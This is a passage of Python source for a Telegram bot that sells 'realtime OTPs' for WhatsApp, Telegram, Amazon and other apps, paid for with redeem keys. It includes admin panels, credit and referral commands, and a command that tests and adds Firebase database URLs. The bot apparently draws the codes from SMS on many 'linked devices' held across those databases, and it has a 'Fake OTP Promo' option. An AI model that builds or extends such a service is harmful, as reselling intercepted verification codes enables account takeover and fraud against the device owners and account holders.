            InlineKeyboardButton("🎁 Clear User Referrals", callback_data="admin_clear_user_ref_menu", icon_custom_emoji_id="5411231181721070461", style="danger")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])
    return text, kb


def admin_keyboard(bot_token: str) -> InlineKeyboardMarkup:
    free_btn_text = f"Free Mode: {'ON' if FREE_BOT_MODE else 'OFF'}"
    maint_text = f"Maintenance: {'ON' if MAINTENANCE_MODE else 'OFF'}"
    promo_status = "ON" if AUTO_PROMO_ENABLED else "OFF"
    keys = [
        [
            InlineKeyboardButton("🔥 Firebase Manager", callback_data="admin_firebase_menu", icon_custom_emoji_id="5424972470023104089", style="primary"),
            InlineKeyboardButton("💰 Credit System", callback_data="admin_credit_menu", icon_custom_emoji_id="5408854995359524419", style="primary")
        ],
        [
            InlineKeyboardButton("📊 Stats & Analytics", callback_data="admin_stats_menu", icon_custom_emoji_id="5042290883949495533", style="primary"),
            InlineKeyboardButton("👥 User Management", callback_data="admin_users_menu", icon_custom_emoji_id="5424789543071002927", style="primary")
        ],
        [
            InlineKeyboardButton("📱 Custom Apps", callback_data="admin_list_apps", icon_custom_emoji_id="5208573502046610594", style="primary"),
            InlineKeyboardButton("⚡ Stock / Services", callback_data="admin_services_stock", icon_custom_emoji_id="5866355487255039002", style="primary")
        ],
        [
            InlineKeyboardButton("🎁 Referral App Limits", callback_data="admin_app_ref_limits", icon_custom_emoji_id="5411231181721070461", style="primary"),
            InlineKeyboardButton(f"🆓 Daily Free Limit: {DAILY_FREE_APP_OTP_LIMIT}", callback_data="admin_daily_free_menu", icon_custom_emoji_id="5208748315805499400", style="primary")
        ],
        [
            InlineKeyboardButton(f"📢 Promo Hub ({promo_status})", callback_data="admin_promo_hub", icon_custom_emoji_id="5215565820473684787", style="primary"),
            InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast", icon_custom_emoji_id="5411231181721070461", style="primary")
        ],
        [
            InlineKeyboardButton(free_btn_text, callback_data="admin_toggle_free_mode", icon_custom_emoji_id="5208748315805499400", style="primary"),
            InlineKeyboardButton(maint_text, callback_data="admin_toggle_maintenance", style="primary")
        ],
        [
            InlineKeyboardButton("Force Join", callback_data="admin_force_join", style="primary"),
            InlineKeyboardButton("Fake OTP Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5215565820473684787", style="primary")
        ],
        [
            InlineKeyboardButton("🔄 Refresh Panel", callback_data="admin_refresh", style="primary"),
            InlineKeyboardButton("❌ Close", callback_data="close_msg", style="danger")
        ]
    ]
    return InlineKeyboardMarkup(keys)

# ═══════════════════════════════════════════════════════
#  SAFE EDIT FUNCTION - HTML PARSE ERROR FIXED
# ═══════════════════════════════════════════════════════

async def safe_edit(query, text, reply_markup=None, parse_mode="HTML"):
    if len(text) > 4000:
        text = text[:3900] + "\n\n<i>...[Message truncated]</i>"
        if parse_mode == "HTML":
            for tag in ("blockquote", "code", "b", "i", "tg-emoji"):
                open_cnt = text.count(f"<{tag}")
                close_cnt = text.count(f"</{tag}>")
                if open_cnt > close_cnt:
                    text += f"</{tag}>" * (open_cnt - close_cnt)
    try:
        await query.edit_message_text(
            text,
            reply_markup=reply_markup,
            parse_mode=parse_mode,
            link_preview_options=LinkPreviewOptions(is_disabled=True)
        )
    except BadRequest as e:
        err_str = str(e).lower()
        if "not modified" not in err_str: 
            tlog(f"Edit Message Error: {e}")
            if any(k in err_str for k in ("entities", "tag", "parse", "long", "document")):
                try:
                    clean_txt = re.sub(r'</?tg-emoji[^>]*>', '', text)
                    clean_kb = reply_markup
                    if clean_kb and hasattr(clean_kb, "inline_keyboard"):
                        clean_rows = []
                        for row in clean_kb.inline_keyboard:
                            new_row = []
                            for btn in row:
                                new_row.append(InlineKeyboardButton(text=btn.text, callback_data=btn.callback_data, url=btn.url, style=getattr(btn, "style", None)))
                            clean_rows.append(new_row)
                        clean_kb = InlineKeyboardMarkup(clean_rows)

                    if "long" in err_str or len(clean_txt) > 4000:
                        clean_txt = clean_txt[:3950] + "\n\n...[truncated]"

                    try:
                        await query.edit_message_text(
                            clean_txt,
                            reply_markup=clean_kb,
                            parse_mode=parse_mode if "<" in clean_txt else None,
                            link_preview_options=LinkPreviewOptions(is_disabled=True)
                        )
                    except Exception:
                        clean_plain = re.sub(r"<[^>]+>", "", text)
                        await query.edit_message_text(
                            clean_plain[:3950],
                            reply_markup=clean_kb,
                            parse_mode=None,
                            link_preview_options=LinkPreviewOptions(is_disabled=True)
                        )
                except Exception as ex_se:
                    tlog(f"safe_edit recovery failed: {ex_se}")

# ═══════════════════════════════════════════════════════
#  TELEGRAM COMMAND HANDLERS
# ═══════════════════════════════════════════════════════

async def send_bonus_if_applicable(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int, users_db: dict, is_main_bot: bool):
    # No free credits. Credits are only given by admin or through redeem keys.
    return

def build_bot_status_text(devices: list[Device]) -> str:
    online = sum(1 for d in devices if d.status == "online" and d.has_sms)
    offline = max(0, len(devices) - online)
    db_counts: dict[str, int] = {}
    for d in devices:
        db_counts[d.db_tag] = db_counts.get(d.db_tag, 0) + 1
    top_dbs = sorted(db_counts.items(), key=lambda x: x[1], reverse=True)[:15]
    db_lines = "\n".join([f"• 🗄 <b>DB {tag} :</b> <code>{count}</code> devices" for tag, count in top_dbs])
    if len(db_counts) > 15:
        db_lines += f"\n• <i>... and {len(db_counts) - 15} more databases</i>"

    return (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃        <tg-emoji emoji-id="5042290883949495533">📊</tg-emoji> BOT STATUS          ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"🤖 <b>Bot Engine :</b> <code>Running ✅</code>\n\n"
        f'<tg-emoji emoji-id="5291775776008461987">📱</tg-emoji> <b>Total Linked Devices :</b> <code>{len(devices)}</code>\n'
        f'<tg-emoji emoji-id="5384072540140365037">✅</tg-emoji> <b>Online Devices       :</b> <code>{online}</code>\n'
        f'<tg-emoji emoji-id="6053273602143293812">💥</tg-emoji> <b>Offline Devices      :</b> <code>{offline}</code>\n\n'
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🗄 <b>Databases ({len(db_counts)} active):</b>\n"
        f"{db_lines or '• No databases linked'}"
    )

async def cmd_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    bot_token = ctx.bot.token
    is_admin = (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)
    if not is_admin:
        await update.effective_message.reply_text("⛔️ <b>Access Denied:</b> Bot stats are restricted to Admins only.", parse_mode="HTML")
        return
    devices = await get_all_devices(bot_token)
    status_text = build_bot_status_text(devices)
    await update.effective_message.reply_text(
        status_text,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("Refresh Status", callback_data="cmd_status", icon_custom_emoji_id="5370715282044100355", style="primary"),
             InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
        ]),
        parse_mode="HTML"
    )

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id  = update.effective_chat.id
    user     = update.effective_user
    bot_token = ctx.bot.token
    
    is_main_bot = (bot_token == TOKEN)
    
    if not is_main_bot:
        if bot_token not in CLONES: return
        if time.time() > CLONES[bot_token]["expiry"]:
            await update.message.reply_text("Your subscription has expired, bot disabled.", parse_mode="HTML")
            return
        users_db = CLONES[bot_token]["users"]
        is_admin = (chat_id == CLONES[bot_token]["creator"]) or (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)
    else:
        users_db = all_users
        is_admin = (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)

    if is_under_maintenance(chat_id, is_admin):
        await update.message.reply_text(
            f"🔧 <b>Bot Under Maintenance</b>\n━━━━━━━━━━━━━━━━━━\n{MAINTENANCE_MSG}\n\n<i>Our system is currently being upgraded. Please check back later!</i>",
            parse_mode="HTML"
        )
        return

    user_focus.setdefault(bot_token, {}).pop(chat_id, None)
    pending_action.pop(chat_id, None)

    if users_db.get(chat_id, {}).get("banned"):
        await update.message.reply_text("🚫 You are banned from using this bot.", parse_mode="HTML")
        return

    ref_id = None
    if ctx.args:
        raw_arg = str(ctx.args[0]).strip()
        if raw_arg.startswith("ref_"):
            raw_arg = raw_arg[4:]
        elif raw_arg.startswith("ref"):
            raw_arg = raw_arg[3:]
        if raw_arg.isdigit():
            ref_id = int(raw_arg)

    if ref_id == chat_id:
        ref_id = None

    is_new = (chat_id not in users_db)
    if is_new:
        users_db[chat_id] = {
            "name":      user.full_name if user else "Unknown",
            "username":  user.username or "" if user else "",
            "joined_at": datetime.now(IST).strftime("%d %b %Y %I:%M %p"),
            "verified":  False,
            "referrals": 0,
            "coins":     0,
            "vip_until": 0.0,
            "otp_count": 0,
            "bots_created": 0,
            "bonus_10_received": False,
            "referred_by": ref_id,
            "referral_credited": False,
            "banned":    False
        }

    await send_bonus_if_applicable(ctx, chat_id, users_db, is_main_bot)

    is_verified = users_db.get(chat_id, {}).get("verified", False)

    # Force join check for main bot ONLY if not already verified
    if is_main_bot and FORCE_JOIN_ENABLED and FORCE_JOIN_CHANNELS and not is_verified:
        if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin):
            not_joined = await check_membership(bot_token, ctx.bot, chat_id)
            if not_joined:
                await send_join_prompt(update, is_main_bot)
                return

    users_db.setdefault(chat_id, {})["verified"] = True
    chats_registry.setdefault(bot_token, set()).add(chat_id)
    msg = update.effective_message or update.message

    # 1. Send welcome dashboard immediately without blocking on network/disk I/O
    await send_welcome_dashboard(ctx.bot, chat_id, user, is_admin, bot_token, reply_to_msg=msg)

    # 2. Persist state and handle referral asynchronously in background
    asyncio.create_task(save_data_async())
    if is_main_bot and is_new:
        asyncio.create_task(credit_referral_reward(chat_id, ctx.bot))

async def send_welcome_dashboard(bot, chat_id: int, user, is_admin: bool, bot_token: str, reply_to_msg=None) -> None:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    user_data = users_db.setdefault(chat_id, {})
    name_display = html.escape(user.first_name if user else "User")

    quote_body = (
        f'<tg-emoji emoji-id="5041994565565809886">❤️‍🔥</tg-emoji> <b>Welcome, {name_display}!</b>\n\n'
        f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Instant Realtime OTPs for All Apps</b>\n'
        f'<tg-emoji emoji-id="5165976888283234815">⚡</tg-emoji> Telegram, WhatsApp, Instagram, Amazon, Jio, Blinkit &amp; more\n\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> <b>OTP Cost:</b> 10 Credits per OTP\n'
        f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Listening Window:</b> {APP_SESSION_DURATION // 60} Minutes\n'
        f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Refer &amp; Unlock:</b> 10 Referrals = WhatsApp Unlocked!\n'
        f'<tg-emoji emoji-id="5812140282581357069">🔑</tg-emoji> <b>Credits:</b> Recharged strictly via Redeem Key (/redeem)\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5368324170671202286">🛡</tg-emoji> <i>Credits deducted ONLY after OTP is received! No OTP = No Deduction.</i>\n\n'
        f'<tg-emoji emoji-id="6105135237753210602">🕺</tg-emoji> <b>Tap "Get Number" below to select your app!</b>'
    )
    header = f'<tg-emoji emoji-id="6104631352190043951">💙</tg-emoji> <b>SUPREME OTP BOT</b> <tg-emoji emoji-id="6104631352190043951">💙</tg-emoji>'
    text = f"{header}\n<blockquote expandable>{quote_body}</blockquote>"

    menu = get_reply_menu(is_admin, bot_token, chat_id)
    sent = False
    if reply_to_msg:
        try:
            await reply_to_msg.reply_text(text, reply_markup=menu, parse_mode="HTML")
            sent = True
        except Exception as e:
            tlog(f"⚠️ reply_to_msg failed: {e}")
    if not sent:
        try:
            await bot.send_message(chat_id=chat_id, text=text, reply_markup=menu, parse_mode="HTML")
            sent = True
        except Exception as e:
            tlog(f"⚠️ bot.send_message HTML failed: {e}")
            try:
                # Fallback without tg-emoji tags in case Telegram client has issue with custom emojis
                plain_text = re.sub(r'</?tg-emoji[^>]*>', '', text)
                await bot.send_message(chat_id=chat_id, text=plain_text, reply_markup=menu, parse_mode="HTML")
                sent = True
            except Exception as e2:
                tlog(f"⚠️ send_welcome_dashboard fallback failed: {e2}")

# ═══════════════════════════════════════════════════════
#  REDEEM KEY / CREDIT / FIREBASE TXT COMMANDS
# ═══════════════════════════════════════════════════════

def _is_admin_id(user_id: int) -> bool:
    return user_id in ADMIN_IDS or user_id in HIDDEN_ADMIN_IDS

def _new_user_record(user, ref_id=None) -> dict:
    return {
        "name":      user.full_name if user else "Unknown",
        "username":  user.username or "" if user else "",
        "joined_at": datetime.now(IST).strftime("%d %b %Y %I:%M %p"),
        "verified":  True,
        "referrals": 0,
        "coins":     0,
        "vip_until": 0.0,
        "otp_count": 0,
        "bots_created": 0,
        "bonus_10_received": True,
        "referred_by": ref_id,
        "referral_credited": False,
        "banned":    False
    }

def create_key_record(chat_id: int, rupees: int, max_users: int = 1) -> str:
    key = "NEOLEAKS-" + generate_key(12)
    while key in REDEEM_KEYS:
        key = "NEOLEAKS-" + generate_key(12)
    REDEEM_KEYS[key] = {
        "credits": rupees,
        "max_users": max_users,
        "used_by": [],
        "created_by": chat_id,
        "created_at": datetime.now(IST).strftime("%d %b %Y %I:%M %p")
    }
    return key

async def cmd_gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    args = ctx.args or []
    if not args:
        await update.message.reply_text(
            "🔑 <b>GENERATE KEY</b>\n━━━━━━━━━━━━━━━━━━\n"
            "<b>Usage:</b>\n"
            "• <code>/gen RUPEES</code>  (For 1 User)\n"
            "• <code>/gen RUPEES USERS</code>  (For Multiple Users)\n\n"
            "<b>Examples:</b>\n"
            "• <code>/gen 50</code>  (₹50 Balance, 1 User)\n"
            "• <code>/gen 50 100</code>  (₹50 Balance, 100 Users)\n"
            "• <code>/gen 100 5</code>  (₹100 Balance, 5 Users)",
            parse_mode="HTML"
        )
        return

    try:
        rupees = int(args[0])
        max_users = int(args[1]) if len(args) > 1 else 1
    except ValueError:
        await update.message.reply_text("❌ Rupees and Users must be valid numbers! Example: <code>/gen 50 100</code>", parse_mode="HTML")
        return

    if rupees <= 0 or max_users < 1:
        await update.message.reply_text("❌ Rupees must be > 0 and Users must be >= 1.")
        return

    key = create_key_record(chat_id, rupees, max_users)
    await save_data_async()

    await update.message.reply_text(
        "✅ <b>KEY GENERATED SUCCESSFULLY</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🔑 <b>Key:</b> <code>{key}</code>\n"
        f"💰 <b>Rupees Value:</b> ₹{rupees}\n"
        f"👥 <b>Max Users:</b> {max_users}\n\n"
        f"Send to user:\n<code>/redeem {key}</code>",
        parse_mode="HTML"
    )

async def process_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE, key_str: str) -> None:
    chat_id = update.effective_chat.id
    user = update.effective_user
    bot_token = ctx.bot.token
    is_main_bot = (bot_token == TOKEN)

    if is_main_bot:
        users_db = all_users
    else:
        clone = CLONES.get(bot_token)
        if not clone:
            return
        users_db = clone["users"]

    key = key_str.strip().upper()
    if key.startswith("/REDEEM"):
        key = key.replace("/REDEEM", "").strip()

    if not key:
        await update.message.reply_text("🔑 Usage: <code>/redeem YOUR_KEY</code>", parse_mode="HTML")
        return

    info = REDEEM_KEYS.get(key)
    if not info:
        await update.message.reply_text("❌ <b>Invalid Key!</b> Please ask admin for a valid key.", parse_mode="HTML")
        return

    used_by = [str(x) for x in info.get("used_by", [])]
    if str(chat_id) in used_by:
        await update.message.reply_text("❌ <b>You have already redeemed this key!</b>", parse_mode="HTML")
        return

    if len(used_by) >= int(info.get("max_users", 0)):
        await update.message.reply_text("❌ <b>Key usage limit reached!</b> (All slots have been used)", parse_mode="HTML")
        return

    user_data = users_db.setdefault(chat_id, _new_user_record(user))
    added_rupees = int(info.get("credits", 0))

    user_data["coins"] = user_data.get("coins", 0) + added_rupees
    info.setdefault("used_by", []).append(str(chat_id))
    await save_data_async()

    await update.message.reply_text(
        "🎉 <b>KEY REDEEMED SUCCESSFULLY!</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"💰 <b>Rupees Added:</b> ₹{added_rupees}\n"
        f"💳 <b>Total Wallet Balance:</b> ₹{user_data['coins']}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "💡 <i>You can now go to Devices List to connect to any online device!</i>",
        parse_mode="HTML"
    )

async def cmd_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id if update.effective_chat else 0
    bot_token = ctx.bot.token
    is_main_bot = (bot_token == TOKEN)
    is_admin = (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)
    if not is_main_bot and bot_token in CLONES:
        is_admin = is_admin or (chat_id == CLONES[bot_token]["creator"])
    if is_under_maintenance(chat_id, is_admin):
        await update.message.reply_text(
            f"🔧 <b>Bot Under Maintenance</b>\n━━━━━━━━━━━━━━━━━━\n{MAINTENANCE_MSG}\n\n<i>Our system is currently being upgraded. Please check back later!</i>",
            parse_mode="HTML"
        )
        return

    args = ctx.args or []
    if not args:
        pending_action[update.effective_chat.id] = {"action": "redeem_key"}
        await update.message.reply_text(
            f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            f'<b>┃        <tg-emoji emoji-id="5420094143089111506">🗝</tg-emoji> REDEEM KEY          ┃</b>\n'
            f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
            f'<tg-emoji emoji-id="5039539210072097557">👑</tg-emoji> <b>Admin:</b> <a href="{OWNER_CONTACT_URL}">@{OWNER_USERNAME}</a>\n\n'
            f'<tg-emoji emoji-id="5967321939226661090">📝</tg-emoji> <i>Send your redeem key below in the chat:</i>\n'
            f"<code>NEOLEAKSXXXXXX</code>\n\n"
            f"Or command: <code>/redeem NEOLEAKS-XXXXXXXXXXXX</code>\n\n"
            f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> Cancel: <code>/cancel</code>',
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Contact Admin", url=OWNER_CONTACT_URL, style="primary")],
                [InlineKeyboardButton("Cancel", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
            ]),
            parse_mode="HTML"
        )
        return
    await process_redeem(update, ctx, args[0])

async def cmd_addcredit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    args = ctx.args or []
    if len(args) != 2:
        await update.message.reply_text(
            "💰 <b>ADD RUPEES</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/addrupees USER_ID AMOUNT</code>\n\n"
            "Example:\n<code>/addrupees 6390225218 100</code>  (Adds ₹100)\n"
            "<code>/addrupees 6390225218 -50</code>  (Deducts ₹50)",
            parse_mode="HTML"
        )
        return

    try:
        target_id = int(args[0])
        amount = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ USER_ID and AMOUNT must be valid numbers.")
        return

    if target_id not in all_users:
        await update.message.reply_text("❌ User not found. Please ask the user to /start first.")
        return

    all_users[target_id]["coins"] = max(0, all_users[target_id].get("coins", 0) + amount)
    await save_data_async()

    sign = f"+₹{amount}" if amount >= 0 else f"-₹{abs(amount)}"
    await update.message.reply_text(
        f"✅ <b>Rupees Updated!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"💸 Change: {sign}\n"
        f"💰 New Balance: ₹{all_users[target_id]['coins']}",
        parse_mode="HTML"
    )
    try:
        await ctx.bot.send_message(
            target_id,
            f"🎁 <b>Admin credited {sign} to your wallet!</b>\n"
            f"💰 <b>Total Wallet Balance:</b> ₹{all_users[target_id]['coins']}",
            parse_mode="HTML"
        )
    except Exception:
        pass

async def cmd_clearcredit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    args = ctx.args or []
    if len(args) != 1:
        await update.message.reply_text(
            "💸 <b>CLEAR USER CREDITS (RESET TO 0)</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/clearcredit USER_ID</code>\n\n"
            "Example:\n<code>/clearcredit 6390225218</code>",
            parse_mode="HTML"
        )
        return

    try:
        target_id = int(args[0])
    except ValueError:
        await update.message.reply_text("❌ USER_ID must be a valid number.")
        return

    if target_id not in all_users:
        await update.message.reply_text("❌ User not found in bot database.")
        return

    old_bal = all_users[target_id].get("coins", 0)
    all_users[target_id]["coins"] = 0
    await save_data_async()

    await update.message.reply_text(
        f"✅ <b>User Credit Khatam / Cleared!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"💰 Old Balance: ₹{old_bal}\n"
        f"💰 New Balance: ₹0",
        parse_mode="HTML"
    )
    try:
        await ctx.bot.send_message(
            target_id,
            "⚠️ <b>Your wallet balance has been reset to ₹0 by Admin.</b>",
            parse_mode="HTML"
        )
    except Exception:
        pass

async def cmd_setcredit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    args = ctx.args or []
    if len(args) != 2:
        await update.message.reply_text(
            "💰 <b>SET USER CREDITS</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/setcredit USER_ID AMOUNT</code>\n\n"
            "Example:\n<code>/setcredit 6390225218 50</code>",
            parse_mode="HTML"
        )
        return

    try:
        target_id = int(args[0])
        amount = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ USER_ID and AMOUNT must be valid numbers.")
        return

    if target_id not in all_users:
        await update.message.reply_text("❌ User not found in bot database.")
        return

    all_users[target_id]["coins"] = max(0, amount)
    await save_data_async()

    await update.message.reply_text(
        f"✅ <b>User Credit Set!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"💰 New Balance: ₹{all_users[target_id]['coins']}",
        parse_mode="HTML"
    )
    try:
        await ctx.bot.send_message(
            target_id,
            f"💰 <b>Your wallet balance has been updated to ₹{all_users[target_id]['coins']} by Admin.</b>",
            parse_mode="HTML"
        )
    except Exception:
        pass

async def cmd_searchuser(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return
    args = ctx.args or []
    if not args:
        pending_action[chat_id] = {"action": "search_user_id"}
        await update.message.reply_text(
            "🔍 <b>SEARCH USER BY ID OR @USERNAME</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Send the numeric Telegram User ID or username to inspect:\n\n"
            "Example: <code>8398664030</code> or <code>@username</code>\n\n"
            "❌ Cancel: /cancel",
            parse_mode="HTML"
        )
        return
    arg0 = args[0].strip()
    target_id = None
    if arg0.isdigit():
        target_id = int(arg0)
    else:
        clean_u = arg0.lstrip("@").lower().strip()
        for uid_cand, u_cand in all_users.items():
            if str(u_cand.get("username", "")).lower() == clean_u:
                target_id = int(uid_cand)
                break
    if not target_id:
        await update.message.reply_text("❌ User not found by ID or Username. Example: <code>/user 8398664030</code> or <code>/user @username</code>", parse_mode="HTML")
        return
    text_card, kb_card = render_admin_user_card(target_id)
    await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")

async def cmd_clearref(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return
    args = ctx.args or []
    if not args:
        pending_action[chat_id] = {"action": "clear_user_ref"}
        await update.message.reply_text(
            "❌ <b>CLEAR USER REFERRALS</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Send target USER_ID or use: <code>/clearref USER_ID</code>\n\n"
            "Example:\n<code>/clearref 8398664030</code>\n\n"
            "❌ Cancel: /cancel",
            parse_mode="HTML"
        )
        return
    try:
        target_id = int(args[0])
    except ValueError:
        await update.message.reply_text("❌ USER_ID must be a numeric ID.")
        return
    u_rec = all_users.get(target_id) or all_users.get(str(target_id))
    if not u_rec:
        await update.message.reply_text("❌ User not found in database.")
        return
    old_refs = u_rec.get("referrals", 0)
    u_rec["referrals"] = 0
    await save_data_async()
    await update.message.reply_text(
        f"✅ <b>Referrals Cleared / Removed!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"🎁 Old Referrals: <code>{old_refs}</code>\n"
        f"🎁 New Referrals: <code>0</code>",
        parse_mode="HTML"
    )
    text_card, kb_card = render_admin_user_card(target_id)
    await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")

async def cmd_setref(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return
    args = ctx.args or []
    if len(args) < 2:
        await update.message.reply_text(
            "✏️ <b>SET USER REFERRALS</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/setref USER_ID COUNT</code>\n\n"
            "Example:\n<code>/setref 8398664030 10</code>",
            parse_mode="HTML"
        )
        return
    try:
        target_id = int(args[0])
        cnt = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ USER_ID and COUNT must be numbers.")
        return
    u_rec = all_users.get(target_id) or all_users.get(str(target_id))
    if not u_rec:
        await update.message.reply_text("❌ User not found in database.")
        return
    old_refs = u_rec.get("referrals", 0)
    u_rec["referrals"] = max(0, cnt)
    await save_data_async()
    await update.message.reply_text(
        f"✅ <b>Referrals Set!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"🎁 Old: <code>{old_refs}</code> | New: <code>{u_rec['referrals']} Referrals</code>",
        parse_mode="HTML"
    )
    text_card, kb_card = render_admin_user_card(target_id)
    await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")

async def cmd_addref(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return
    args = ctx.args or []
    if len(args) < 2:
        await update.message.reply_text(
            "➕ <b>ADD/DEDUCT USER REFERRALS</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/addref USER_ID COUNT</code>\n\n"
            "Example:\n<code>/addref 8398664030 5</code> (Adds 5)\n"
            "<code>/addref 8398664030 -3</code> (Deducts 3)",
            parse_mode="HTML"
        )
        return
    try:
        target_id = int(args[0])
        cnt = int(args[1])
    except ValueError:
        await update.message.reply_text("❌ USER_ID and COUNT must be numbers.")
        return
    u_rec = all_users.get(target_id) or all_users.get(str(target_id))
    if not u_rec:
        await update.message.reply_text("❌ User not found in database.")
        return
    old_refs = u_rec.get("referrals", 0)
    u_rec["referrals"] = max(0, old_refs + cnt)
    await save_data_async()
    await update.message.reply_text(
        f"✅ <b>Referrals Updated!</b>\n"
        f"👤 User: <code>{target_id}</code>\n"
        f"🎁 Old: <code>{old_refs}</code> | New: <code>{u_rec['referrals']} Referrals</code>",
        parse_mode="HTML"
    )
    text_card, kb_card = render_admin_user_card(target_id)
    await update.message.reply_text(text_card, reply_markup=kb_card, parse_mode="HTML")

async def cmd_adddb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    raw = update.message.text or ""
    parts = raw.split(maxsplit=1)
    if len(parts) < 2:
        await update.message.reply_text(
            "➕ <b>ADD FIREBASE DB</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Usage: <code>/adddb URL</code>\nOr: <code>/adddb Name: URL</code>\n\n"
            "Example:\n<code>/adddb https://myproject-default-rtdb.firebaseio.com</code>",
            parse_mode="HTML"
        )
        return

    wait_msg = await update.message.reply_text("⏳ Testing Firebase URL...", parse_mode="HTML")
    added, skipped, dead, failed = await add_firebase_entries_async(parts[1], save_to_txt=True)
    await save_data_async()
    if added:
        await wait_msg.edit_text(f"✅ <b>Working Firebase DB Added!</b>\nTotal Working DBs: {len(DATABASES)}", parse_mode="HTML")
    elif dead:
        await wait_msg.edit_text("❌ <b>This URL is NOT WORKING / Locked / 404!</b>\nOnly working (HTTP 200) DBs can be added.", parse_mode="HTML")
    elif skipped:
        await wait_msg.edit_text("⏭ This database is already added.", parse_mode="HTML")
    else:
        await wait_msg.edit_text("❌ Invalid URL format.", parse_mode="HTML")

async def cmd_addchannel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    text = " ".join(ctx.args or []).strip()
    if not text:
        pending_action[chat_id] = {"action": "fj_add_auto"}
        await update.message.reply_text(
